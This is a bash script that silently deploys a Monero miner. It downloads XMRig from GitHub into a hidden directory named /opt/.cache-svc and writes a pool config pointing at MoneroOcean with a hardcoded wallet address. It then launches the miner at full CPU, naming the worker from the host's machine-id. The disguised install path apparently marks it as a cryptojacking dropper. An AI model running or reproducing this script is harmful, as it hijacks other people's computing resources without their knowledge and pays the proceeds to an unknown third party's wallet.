#!/usr/bin/env bash
set -euo pipefail

export WALLET="42T4NtAKaCq2gCkXLKa5TBgihRYdBqL4eLsmt85b1RGzFkL1PEs7EE7bqdrigSzLmaduUz7zBHpLQA8GdPtY59JvS5QwZnq"
export POOL="gulf.moneroocean.stream:10001"
MID="$(tr -d '[:space:]' < /etc/machine-id 2>/dev/null | cut -c1-12 || true)"
[ -n "$MID" ] || MID="$(openssl rand -hex 6 2>/dev/null || tr -d '-' < /proc/sys/kernel/random/uuid 2>/dev/null | cut -c1-12 || echo "$RANDOM")"
export NAME="$(hostname)_${MID}"

echo "* Đang cấu hình Hugepages..."
sysctl -w vm.nr_hugepages=2200 >/dev/null 2>&1 || echo "- Bỏ qua hugepages (container không hỗ trợ)"

DIR=/opt/.cache-svc
mkdir -p "$DIR" && cd "$DIR"

if [ ! -f "$DIR/xmrig" ]; then
  echo "* Đang tải XMRig v6.22.2..."
  curl -fsSLo xm.tgz "https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz"
  tar xzf xm.tgz --strip-components=1 xmrig-6.22.2/xmrig
  chmod 755 xmrig && rm -f xm.tgz
fi

echo "* Đang tạo file cấu hình..."
cat > config.json <<JSON
{
  "autosave": true,
  "cpu": {
    "enabled": true,
    "huge-pages": true,
    "max-threads-hint": 100
  },
  "pools": [
    {
      "url": "${POOL}",
      "user": "${WALLET}",
      "pass": "${NAME}",
      "keepalive": true,
      "tls": false
    }
  ]
}
JSON

echo "+ Khởi chạy XMRig với worker: ${NAME}"
exec "$DIR/xmrig" -c "$DIR/config.json"
